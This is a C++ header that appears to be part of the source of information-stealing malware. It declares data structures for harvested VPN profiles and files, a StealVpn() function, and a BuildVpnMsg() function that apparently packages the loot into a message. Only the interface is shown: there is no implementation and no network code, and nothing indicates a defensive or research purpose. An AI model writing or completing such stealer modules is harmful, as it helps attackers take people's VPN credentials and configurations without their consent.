#pragma once
#include <string>
#include <vector>
#include <cstdint>

struct VpnFile {
    std::string rel;
    std::vector<uint8_t> data;
};

struct VpnOut {
    bool found = false;
    long nfiles = 0;
    std::vector<std::string> profiles;
    std::vector<VpnFile> files;
    std::string summary;
};

VpnOut StealVpn();
std::string BuildVpnMsg(const VpnOut& v);
